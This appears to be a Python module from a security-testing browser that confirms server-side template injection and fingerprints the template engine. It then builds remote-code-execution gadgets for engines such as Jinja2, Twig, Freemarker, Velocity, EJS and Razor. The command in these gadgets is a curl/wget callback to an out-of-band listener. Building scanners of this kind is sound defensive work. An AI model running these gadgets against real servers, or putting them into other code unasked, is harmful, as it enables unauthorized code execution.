#------------------------------------------------------------------------------
# Wyrm — wyrm/security/ssti.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""Server-side template injection (SSTI) — confirmation and engine fingerprinting.

A reflected value is only a *suspected* SSTI. This promotes that suspicion to a confirmed finding the way a
bug hunter does by hand, non-destructively:

1. **Arithmetic differential.** Send a template expression whose result is a product of two fresh random
   operands (``{{a*b}}``, ``${a*b}``, ``#{a*b}`` …). If the *product* comes back but the literal expression
   does not, the server evaluated it — that is template evaluation, not plain reflection. Random operands keep
   the product from colliding with numbers already on the page.
2. **Engine fingerprint.** Which syntax evaluated narrows the engine family; a second differential probe
   (``{{7*'7'}}`` → ``7777777`` on Jinja2 vs ``49`` on Twig, etc.) pins the exact engine.
3. **RCE escalation (opt-in, OOB-confirmed).** Once the engine is known, Wyrm emits that engine's
   code-execution gadget with the command fixed to a single callback to the OOB listener — a hit proves RCE
   while reading, writing and deleting nothing on the target.

This module is pure logic (no Qt, no network): it builds probe strings, decides whether a response shows
evaluation, maps evidence to engines and crafts the (benign) RCE gadget text. The panel does the sending and
the OOB polling. Fully unit-tested.
"""
from __future__ import annotations

import random

# --------------------------------------------------------------------------------------------------
# Step 1 — arithmetic differential probes.
#
# Each syntax family wraps "a*b" in a different template delimiter. The families that evaluate tell us which
# engine(s) could be in play. We never send a destructive expression here — just arithmetic.
# --------------------------------------------------------------------------------------------------

#: family key -> (human label, delimiter template with {E} where the "a*b" expression goes, candidate engines)
_FAMILIES: list[tuple[str, str, str, tuple[str, ...]]] = [
    ("curly",  "{{E}}",      "{{ a*b }}",   ("Jinja2", "Twig", "Nunjucks", "Django", "Handlebars")),
    ("dollar", "${E}",       "${ a*b }",    ("Freemarker", "Velocity", "JSP EL", "Spring EL", "Thymeleaf")),
    ("hash",   "#{E}",       "#{ a*b }",    ("Ruby ERB (#{})", "Thymeleaf", "Slim", "JSP EL (#{})")),
    ("erb",    "<%= E %>",   "<%= a*b %>",  ("ERB", "EJS")),
    ("razor",  "@(E)",       "@( a*b )",    ("Razor (ASP.NET)",)),
    ("dollar2", "${{E}}",    "${{ a*b }}",  ("Smarty", "Mako", "Jinja2 (${{}})")),
]


def random_operands(rng: random.Random | None = None) -> tuple[int, int]:
    """Two distinctive 3–4 digit operands whose product is unlikely to already appear on the page. Deterministic
    when you pass your own seeded ``Random`` (tests do); otherwise fresh each call."""
    r = rng or random.Random()
    return r.randint(101, 999), r.randint(101, 999)


def _expr(a: int, b: int) -> str:
    return f"{a}*{b}"


def arithmetic_probes(a: int, b: int) -> list[dict]:
    """Build one arithmetic probe per syntax family for operands ``a``, ``b``.

    Each probe is ``{"family", "label", "payload", "product", "expr", "engines"}``: send ``payload`` at the
    injection point, then feed the response to :func:`evaluated`."""
    product = str(a * b)
    expr = _expr(a, b)
    out = []
    for family, delim, label, engines in _FAMILIES:
        payload = delim.replace("E", expr)
        out.append({"family": family, "label": label, "payload": payload,
                    "product": product, "expr": expr, "engines": list(engines)})
    return out


def evaluated(response: str, product: str, payload: str) -> dict:
    """Did the server *evaluate* the expression (SSTI) or merely reflect it?

    Evaluation = the arithmetic ``product`` appears in the response while the literal ``payload`` does not.
    Returns ``{"reflected", "evaluated"}``. (If both the payload and the product appear — e.g. the product
    also occurs elsewhere on the page — we treat it as reflection only, to avoid a false positive.)"""
    resp = response or ""
    reflected = bool(payload) and payload in resp
    has_product = bool(product) and product in resp
    return {"reflected": reflected, "evaluated": has_product and not reflected}


def candidate_engines(families: list[str]) -> list[str]:
    """Union of candidate engines for the syntax families that evaluated (first-seen order, de-duplicated)."""
    lookup = {f: engines for f, _d, _l, engines in _FAMILIES}
    seen: list[str] = []
    for fam in families:
        for e in lookup.get(fam, ()):  # type: ignore[union-attr]
            if e not in seen:
                seen.append(e)
    return seen


# --------------------------------------------------------------------------------------------------
# Step 2 — fingerprint the exact engine with a second differential probe.
#
# The classic decision point (PortSwigger): when "{{...}}" evaluates it is Python (Jinja2) *or* PHP (Twig).
# "{{7*'7'}}" tells them apart — Python repeats the string ("7777777"), PHP multiplies ("49"). The dollar
# family splits Freemarker from Velocity the same way. Each entry gives the follow-up payload and how to read it.
# --------------------------------------------------------------------------------------------------

#: family -> {"payload", "note", "cases": {expected-substring: engine}, "fallthrough": engine}
_NARROW: dict[str, dict] = {
    "curly": {
        "payload": "{{7*'7'}}",
        "note": "Python repeats the string, PHP multiplies — tells Jinja2 from Twig.",
        "cases": {"7777777": "Jinja2", "49": "Twig"},
        "fallthrough": "Nunjucks/Handlebars (JS)",
    },
    "dollar": {
        "payload": "${7*7}${7*'7'}",
        "note": "Freemarker evaluates 7*7=49 and errors on 7*'7'; Velocity needs #set.",
        "cases": {"49": "Freemarker", "7777777": "Smarty/Mako"},
        "fallthrough": "Velocity / JSP EL / Spring EL",
    },
    "hash": {
        "payload": '#{ 7*7 }',
        "note": "Ruby ERB's #{} interpolation and Thymeleaf both evaluate this.",
        "cases": {"49": "Ruby ERB / Thymeleaf"},
        "fallthrough": "Thymeleaf / Slim",
    },
    "erb": {
        "payload": "<%= 7*7 %>",
        "note": "Ruby ERB and Node EJS share this tag.",
        "cases": {"49": "ERB / EJS"},
        "fallthrough": "ERB / EJS",
    },
    "razor": {
        "payload": "@(7*7)",
        "note": "ASP.NET Razor.",
        "cases": {"49": "Razor (ASP.NET)"},
        "fallthrough": "Razor (ASP.NET)",
    },
    "dollar2": {
        "payload": "${{7*7}}",
        "note": "Smarty and Mako use ${{}}.",
        "cases": {"49": "Smarty / Mako"},
        "fallthrough": "Smarty / Mako",
    },
}


def narrowing_probe(family: str) -> dict | None:
    """The follow-up probe that pins the exact engine for an evaluating ``family``; None if we have none."""
    n = _NARROW.get(family)
    if not n:
        return None
    return {"family": family, "payload": n["payload"], "note": n["note"]}


def identify_engine(family: str, response: str) -> str:
    """Read a narrowing probe's `response` for `family` and return the pinned engine (or the family's
    best-guess fallthrough when no case matches)."""
    n = _NARROW.get(family)
    if not n:
        return "unknown"
    resp = response or ""
    for needle, engine in n["cases"].items():
        if needle in resp:
            return engine
    return n["fallthrough"]


# --------------------------------------------------------------------------------------------------
# Step 3 — a BENIGN, OOB-confirmed RCE gadget for the identified engine.
#
# The gadget's only action is a single HTTP GET to Wyrm's OOB listener. A callback on that token proves the
# template engine executed our code — remote code execution — while nothing on the target is read, written or
# deleted. Scope-gated and opt-in in the panel.
# --------------------------------------------------------------------------------------------------

#: engine -> (short note, gadget template with {CMD} substituted). Normalised engine keys (lowercased, first word).
_GADGETS: dict[str, tuple[str, str]] = {
    "jinja2":     ("Jinja2 — reach os.system via the object graph",
                   "{{ cycler.__init__.__globals__.os.popen('{CMD}').read() }}"),
    "twig":       ("Twig — filter chain to system()",
                   "{{ ['{CMD}']|map('system')|join }}"),
    "nunjucks":   ("Nunjucks — Node child_process via the global range constructor",
                   "{{ range.constructor(\"return global.process.mainModule.require('child_process')"
                   ".execSync('{CMD}')\")() }}"),
    "freemarker": ("Freemarker — Execute utility",
                   "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ ex(\"{CMD}\") }"),
    "velocity":   ("Velocity — Runtime.exec via reflection",
                   "#set($e=\"\")#set($rt=$e.class.forName('java.lang.Runtime'))"
                   "$rt.getMethod('exec',$e.class).invoke($rt.getMethod('getRuntime').invoke(null),'{CMD}')"),
    "smarty":     ("Smarty — {system}",
                   "{system('{CMD}')}"),
    "mako":       ("Mako — embedded Python",
                   "${ __import__('os').popen('{CMD}').read() }"),
    "erb":        ("Ruby ERB — backticks",
                   "<%= `{CMD}` %>"),
    "ejs":        ("Node EJS — child_process",
                   "<%= global.process.mainModule.require('child_process').execSync('{CMD}') %>"),
    "thymeleaf":  ("Thymeleaf — Spring EL Runtime.exec",
                   "#{T(java.lang.Runtime).getRuntime().exec('{CMD}')}"),
    "razor":      ("Razor — System.Diagnostics.Process",
                   "@(System.Diagnostics.Process.Start(\"/bin/sh\",\"-c {CMD}\"))"),
    "handlebars": ("Handlebars — prototype gadget (requires a sink; see notes)",
                   "{{#with \"s\" as |string|}}{{this.push (lookup string.sub \"constructor\")}}{{/with}}"),
}

#: how a human-readable engine name maps onto a gadget key.
_ENGINE_ALIASES = {
    "jinja2": "jinja2", "jinja": "jinja2", "django": "jinja2",
    "twig": "twig", "nunjucks": "nunjucks", "handlebars": "handlebars",
    "freemarker": "freemarker", "velocity": "velocity", "smarty": "smarty",
    "mako": "mako", "erb": "erb", "ejs": "ejs", "thymeleaf": "thymeleaf", "razor": "razor",
}


def _gadget_key(engine: str) -> str | None:
    e = (engine or "").lower()
    for token in e.replace("/", " ").replace("(", " ").split():
        if token in _ENGINE_ALIASES:
            return _ENGINE_ALIASES[token]
    return None


def oob_command(url: str) -> str:
    """A benign proof command: fetch the OOB `url` so a single callback confirms code execution — one HTTP GET,
    nothing else (no file read/write, no shell beyond the fetch)."""
    u = (url or "").replace("'", "").replace('"', "").replace("`", "").strip()
    return f"curl -s {u} || wget -qO- {u}"


def rce_payloads(engine: str, oob_url: str) -> dict:
    """Build the (benign) RCE gadget for `engine`, command fixed to fetch `oob_url`.

    Returns ``{"engine", "cmd", "ready", "note", "payload"?}``. ``ready`` is True when Wyrm has a gadget for
    that engine; otherwise ``payload`` is omitted and ``note`` explains why."""
    cmd = oob_command(oob_url)
    key = _gadget_key(engine)
    if key is None:
        return {"engine": engine, "cmd": cmd, "ready": False,
                "note": "No built-in gadget for this engine — confirm the engine with the fingerprint probe "
                        "first, or craft a gadget by hand. The arithmetic eval already proves SSTI."}
    note, tmpl = _GADGETS[key]
    return {"engine": engine, "cmd": cmd, "ready": True, "note": note,
            "payload": tmpl.replace("{CMD}", cmd)}


def verdict_eval(is_evaluated: bool) -> dict:
    """Verdict after the arithmetic differential: evaluation = confirmed SSTI."""
    return {"confirmed": bool(is_evaluated),
            "detail": ("The server evaluated the template expression (the product came back, the literal did "
                       "not): server-side template injection confirmed." if is_evaluated else
                       "No evaluation — the value was reflected literally or not at all. Try another injection "
                       "point or syntax family; this is not SSTI on this parameter.")}


def verdict_rce(oob_hit: bool) -> dict:
    """RCE is confirmed only when the OOB listener saw the callback token."""
    return {"confirmed": bool(oob_hit),
            "detail": ("Callback received — the template engine executed our command: remote code execution "
                       "confirmed." if oob_hit else
                       "No callback yet. The gadget may not match the exact engine/version, the sandbox may "
                       "block it, or the target can't reach your OOB listener. The arithmetic eval still "
                       "stands as confirmed SSTI.")}
